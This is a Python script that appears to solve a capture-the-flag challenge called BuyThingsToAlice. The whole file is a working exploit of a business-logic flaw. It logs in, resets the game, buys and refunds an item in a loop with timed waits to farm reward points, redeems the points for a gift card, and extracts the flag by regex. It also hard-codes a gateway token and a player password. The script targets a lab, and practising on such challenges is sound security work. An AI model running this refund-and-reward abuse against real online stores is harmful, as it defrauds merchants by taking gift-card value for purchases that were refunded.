import argparse
import json
import re
import time
from urllib.parse import parse_qsl, urlparse

import requests


DEFAULT_GATEWAY = (
    "gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=eyJleHAiOjE3NzU4ODQxOTUsInJvdXRlIjoidGVhbS0xMC0xMS1idXl0aGluZ3N0b2FsaWNlLTE3NzU4ODIzODMifQ.0NqefW2gubYkdpxdUYogOaIGXqyWOnVeECsYM_F_z6E"
)

USERNAME = "player1"
PASSWORD = "Player1@2026"
PRODUCT_ID = 10
PRODUCT_PRICE = 49000
POINTS_PER_PURCHASE = 49
TARGET_POINTS = 1000
REFUND_WAIT_SECONDS = 10.3
REFUND_INITIAL_WAIT = 10.0
REFUND_RETRY_WAIT = 0.35


def log_step(number, title):
    print(f"[STEP {number}] {title}")


def log_info(message):
    print(f"  - {message}")


def parse_gateway(gateway):
    parsed = urlparse("http://" + gateway)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    token = query.get("fctftoken")
    if not token:
        raise SystemExit("Gateway is missing fctftoken")
    return base_url, token


def bootstrap_gateway(session, base_url, token):
    response = session.get(
        f"{base_url}/?fctftoken={token}",
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code != 302:
        raise SystemExit(
            f"Gateway bootstrap failed: HTTP {response.status_code}\n{response.text}"
        )


def expect_json(response, context):
    if not response.ok:
        raise SystemExit(f"{context} failed: HTTP {response.status_code}\n{response.text}")
    try:
        return response.json()
    except Exception as exc:
        raise SystemExit(f"{context} did not return valid JSON:\n{response.text}") from exc


def jget(session, base_url, path):
    return expect_json(session.get(f"{base_url}{path}", timeout=10), f"GET {path}")


def jpost(session, base_url, path, body=None):
    return expect_json(session.post(f"{base_url}{path}", json=body, timeout=10), f"POST {path}")


def raw_post_json(session, base_url, path, body=None):
    response = session.post(f"{base_url}{path}", json=body, timeout=10)
    try:
        data = response.json()
    except Exception as exc:
        raise SystemExit(
            f"POST {path} did not return valid JSON: HTTP {response.status_code}\n{response.text}"
        ) from exc
    return response.status_code, data


def refund_with_retry(session, base_url, order_id):
    status_code, response = raw_post_json(session, base_url, f"/api/orders/{order_id}/refund")
    if status_code == 200 and response.get("success"):
        return response, 1

    attempts = 1
    while True:
        time.sleep(REFUND_RETRY_WAIT)
        attempts += 1
        status_code, response = raw_post_json(session, base_url, f"/api/orders/{order_id}/refund")
        if status_code == 200 and response.get("success"):
            return response, attempts
        if status_code != 429:
            raise SystemExit(f"Refund failed: {json.dumps(response, ensure_ascii=True)}")


def main():
    parser = argparse.ArgumentParser(
        description="Exploit the BuyThingsToAlice business-logic flaw."
    )
    parser.add_argument(
        "--gateway",
        default=DEFAULT_GATEWAY,
        help="Gateway URL in the form host:port?fctftoken=...",
    )
    args = parser.parse_args()

    log_step(1, "Parse gateway and bootstrap routed session")
    base_url, gateway_token = parse_gateway(args.gateway)
    session = requests.Session()
    session.trust_env = False
    bootstrap_gateway(session, base_url, gateway_token)
    log_info(f"Base URL: {base_url}")
    log_info(f"Gateway cookie set: {session.cookies.get_dict()}")

    log_step(2, "Login with the provided player account")
    login = jpost(
        session,
        base_url,
        "/api/auth/login",
        {"username": USERNAME, "password": PASSWORD},
    )
    if not login.get("success"):
        raise SystemExit(f"Login failed: {json.dumps(login, ensure_ascii=True)}")
    log_info(f"Logged in as: {login['user']['username']}")
    log_info(f"Session cookies after login: {session.cookies.get_dict()}")
    jsessionid = session.cookies.get("JSESSIONID")
    if jsessionid:
        log_info(f"JSESSIONID: {jsessionid}")

    log_step(3, "Reset the game to a clean state")
    reset = jpost(session, base_url, "/api/reset")
    log_info(f"Reset response: {json.dumps(reset, ensure_ascii=True)}")

    wallet = jget(session, base_url, "/api/wallet/balance")
    log_info(f"Starting balance: {wallet['balance']}")
    log_info(f"Starting points: {wallet['points']}")

    log_step(4, "Abuse the reward/refund logic to farm points")
    cycles = (TARGET_POINTS + POINTS_PER_PURCHASE - 1) // POINTS_PER_PURCHASE
    log_info(
        f"Using product {PRODUCT_ID} costing {PRODUCT_PRICE} with {POINTS_PER_PURCHASE} points each"
    )
    log_info(f"Required purchases: {cycles}")
    log_info(f"Refund cooldown strategy: wait {REFUND_INITIAL_WAIT:.1f}s, then retry every {REFUND_RETRY_WAIT:.2f}s")

    for i in range(1, cycles + 1):
        buy = jpost(
            session,
            base_url,
            "/api/orders/create",
            {"product_id": PRODUCT_ID, "quantity": 1, "payment": "balance"},
        )
        if not buy.get("success"):
            raise SystemExit(f"Purchase failed: {json.dumps(buy, ensure_ascii=True)}")

        order = buy["order"]
        log_info(
            f"Buy {i}/{cycles}: order={order['id']} balance={buy['newBalance']} points={buy['newPoints']}"
        )

        if i < cycles:
            if i < cycles - 1:
                time.sleep(REFUND_INITIAL_WAIT)
            refund, attempts = refund_with_retry(session, base_url, order["id"])
            log_info(
                f"Refund {i}/{cycles - 1}: refunded={refund['refundedAmount']} newBalance={refund['newBalance']} attempts={attempts}"
            )

    log_step(5, "Redeem 1000 points into a 100,000 gift card")
    before_redeem = jget(session, base_url, "/api/wallet/balance")
    log_info(f"Balance before redeem: {before_redeem['balance']}")
    log_info(f"Points before redeem: {before_redeem['points']}")

    redeem = jpost(session, base_url, "/api/rewards/redeem", {"points_amount": TARGET_POINTS})
    if not redeem.get("success"):
        raise SystemExit(f"Redeem failed: {json.dumps(redeem, ensure_ascii=True)}")
    log_info(f"Gift card code: {redeem['giftCard']['code']}")
    log_info(f"Gift card value: {redeem['giftCardValue']}")
    log_info(f"Remaining points: {redeem['remainingPoints']}")

    log_step(6, "Open the result page and extract the flag")
    # Refresh state endpoints first. In testing, this matches the frontend flow and
    # ensures the win condition is reflected before loading /result.
    wallet_after = jget(session, base_url, "/api/wallet/balance")
    rewards_after = jget(session, base_url, "/api/rewards/balance")
    giftcards_after = jget(session, base_url, "/api/giftcards/")
    log_info(f"Wallet after redeem: {json.dumps(wallet_after, ensure_ascii=True)}")
    log_info(f"Rewards after redeem: {json.dumps(rewards_after, ensure_ascii=True)}")
    log_info(f"Gift cards after redeem: {json.dumps(giftcards_after, ensure_ascii=True)}")

    result = session.get(f"{base_url}/result", timeout=10)
    if not result.ok:
        raise SystemExit(f"GET /result failed: HTTP {result.status_code}\n{result.text}")

    match = re.search(r'[A-Za-z0-9_]+\{[^}]+\}', result.text)
    if not match:
        print()
        print("[RESULT PAGE]")
        print(result.text)
        raise SystemExit("Could not find a flag in /result")

    print()
    print("[SESSION]")
    print(json.dumps(session.cookies.get_dict(), ensure_ascii=True))
    if jsessionid:
        print(f"JSESSIONID={jsessionid}")
    print()
    print("[RESULT]")
    print(match.group(0))


if __name__ == "__main__":
    main()
